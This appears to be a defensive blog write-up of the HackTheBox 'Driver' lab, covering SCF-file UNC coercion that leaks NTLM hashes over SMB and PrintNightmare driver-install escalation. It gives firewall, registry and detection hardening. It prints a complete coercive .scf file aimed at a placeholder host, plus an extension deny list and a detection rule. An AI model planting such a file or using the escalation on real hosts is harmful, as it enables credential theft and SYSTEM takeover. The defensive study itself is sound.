---
title: "HTB — Driver: Blocking Untrusted Print Drivers & Outbound SMB Egress"
description: "Blocking outbound TCP 445 at egress firewalls and restricting Point and Print policies — practical walkthrough, root-cause analysis, and defensive engineering checklist."
pubDate: "2024-01-19"
slug: "htb-driver-smb-scf-and-printer-driver-hardening"
category: "Linux"
series: "hackthebox"
seriesOrder: 30
difficulty: "Beginner"
tags: ["hackthebox", "networking", "priv-esc", "blue-team"]
officialUrl: "https://profile.hackthebox.com/profile/01a2bbfa-b13a-760c-942d-f93a41c479c3"
featured: false
comments: true
readingTime: 4
---

Yahallo~! **SuiiKawaii** here! 💙☄️ **HTB — Driver** is a sharp Windows/networking lab that spotlights two classic enterprise headaches: **outbound SMB credential coercion** triggered by uploaded `.scf` files on a file-backed firmware portal, and **PrintNightmare** (`Point and Print` privilege escalation) on the Print Spooler service. Let's break down both mechanics and how defenders eliminate them at scale.

![Suisei Intro](/assets/images/picoctf/suisei-9.gif)

---

## Initial Footing: Printer Upload Portals & UNC Path Coercion

In **Driver**, a web portal accepts printer firmware uploads and writes them to an SMB-backed folder monitored by a host process or user browsing the share. When a user uploads a Windows Shell Command File (`.scf`), `.url`, or `.lnk` referencing a remote UNC path (`\\<external-host>\share\icon.ico`), Windows Explorer automatically resolves the `IconFile` target over SMB (`TCP 445`) to render the folder icon—sending the local user's Net-NTLMv2 challenge-response hash straight to whatever listener answers on port `445`.

```ini
; Example of a UNC-coercive .scf artifact (for defensive analysis only)
[Shell]
Command=2
IconFile=\\10.10.x.x\audit-share\preview.ico
[Taskbar]
Command=ToggleDesktop
```

Notice there is no memory corruption or macro prompt required—just Windows Explorer parsing a shell shortcut inside a directory that an untrusted web upload was allowed to populate.

---

## Hardening the Upload Handler & Blocking Outbound SMB Egress

Stopping UNC coercion requires defense in depth across both the web application and the host/perimeter firewall:

1. **Strict extension allowlisting:** A printer firmware portal should accept only vetted firmware/driver extensions (such as `.bin` or signed `.cab`) and reject `.scf`, `.url`, `.lnk`, `.library-ms`, and `.searchConnector-ms` completely.
2. **Quarantine uploads outside Explorer-browsed shares:** Store uploaded files in object storage or a non-SMB staging directory with randomized filenames.
3. **Block outbound TCP `445` and `139` at egress:** Servers and workstations almost never need to initiate SMB connections to untrusted external subnets or the internet.

Apply outbound SMB egress filtering via PowerShell on Windows hosts (and mirror it on perimeter firewalls):

```powershell
# Block outbound SMB (TCP 445) and NetBIOS (TCP 139) to untrusted networks
New-NetFirewallRule `
  -DisplayName "Block-Outbound-SMB-445" `
  -Direction Outbound `
  -Protocol TCP `
  -RemotePort 445 `
  -Action Block `
  -Profile Any

New-NetFirewallRule `
  -DisplayName "Block-Outbound-NetBIOS-139" `
  -Direction Outbound `
  -Protocol TCP `
  -RemotePort 139 `
  -Action Block `
  -Profile Any
```

---

## PrintNightmare & Point and Print Policy Misconfigurations

Once a local or WinRM foothold exists, **Driver** transitions to a classic **PrintNightmare** (`CVE-2021-34527`) misconfiguration. When the Windows Print Spooler (`Spooler`) is running and `Point and Print Restrictions` allow non-administrators to install drivers without elevation (`RestrictDriverInstallationToAdministrators = 0` or `NoWarningNoElevationOnInstall = 1`), any low-privilege user can invoke `RpcAddPrinterDriverEx` to load an arbitrary DLL inside `spoolsv.exe` as `NT AUTHORITY\SYSTEM`.

Audit and enforce safe Print Spooler settings via PowerShell / Group Policy:

```powershell
# 1. Disable Print Spooler completely on servers that do not host printers
Stop-Service -Name Spooler -Force
Set-Service -Name Spooler -StartupType Disabled

# 2. If printing IS required, enforce admin-only driver installation (KB5005652 mitigation)
$ppPath = "HKLM:\SOFTWARE\Policies\Microsoft\Windows NT\Printers\PointAndPrint"
New-Item -Path $ppPath -Force | Out-Null
Set-ItemProperty -Path $ppPath -Name "RestrictDriverInstallationToAdministrators" -Value 1 -Type DWord
Set-ItemProperty -Path $ppPath -Name "NoWarningNoElevationOnInstall" -Value 0 -Type DWord
Set-ItemProperty -Path $ppPath -Name "UpdatePromptSettings" -Value 0 -Type DWord

# Verify applied registry values
Get-ItemProperty -Path $ppPath | Select-Object RestrictDriverInstallationToAdministrators, NoWarningNoElevationOnInstall, UpdatePromptSettings
```

Expected audit output:

```text
RestrictDriverInstallationToAdministrators : 1
NoWarningNoElevationOnInstall              : 0
UpdatePromptSettings                       : 0
```

---

## Detection Telemetry & SOC Visibility

Even after patching and egress blocking, blue teams should alert on unexpected outbound `445/tcp` attempts from desktop shells (`explorer.exe`) or anomalous driver-load events in `Microsoft-Windows-PrintService/Admin`:

```yaml
title: Unexpected Outbound SMB Connection from Shell or Spooler
status: stable
logsource:
  category: network_connection
  product: windows
detection:
  selection:
    Initiated: 'true'
    DestinationPort: 445
    Image|endswith:
      - '\explorer.exe'
      - '\spoolsv.exe'
  filter_private_rfc1918:
    DestinationIp|cidr:
      - '10.0.0.0/8'
      - '172.16.0.0/12'
      - '192.168.0.0/16'
  condition: selection and not filter_private_rfc1918
level: high
```

---

## Hardening Checklist

- **Deny outbound SMB at perimeter and host firewalls:** Block `445/tcp` and `139/tcp` egress universally, and enable SMB signing plus Extended Protection for Authentication (EPA) internally.
- **Filter Explorer-triggering upload extensions:** Reject `.scf`, `.url`, `.lnk`, and `.library-ms` in upload endpoints, and never expose upload directories over SMB shares.
- **Disable Spooler or enforce `RestrictDriverInstallationToAdministrators=1`:** Remove `Spooler` from domain controllers and non-print servers, and require signed, admin-approved printer drivers everywhere else.

Until next time — **Otsumachi!!** 💙☄️✨

![Otsumachi](/assets/images/krypton/sui.gif)
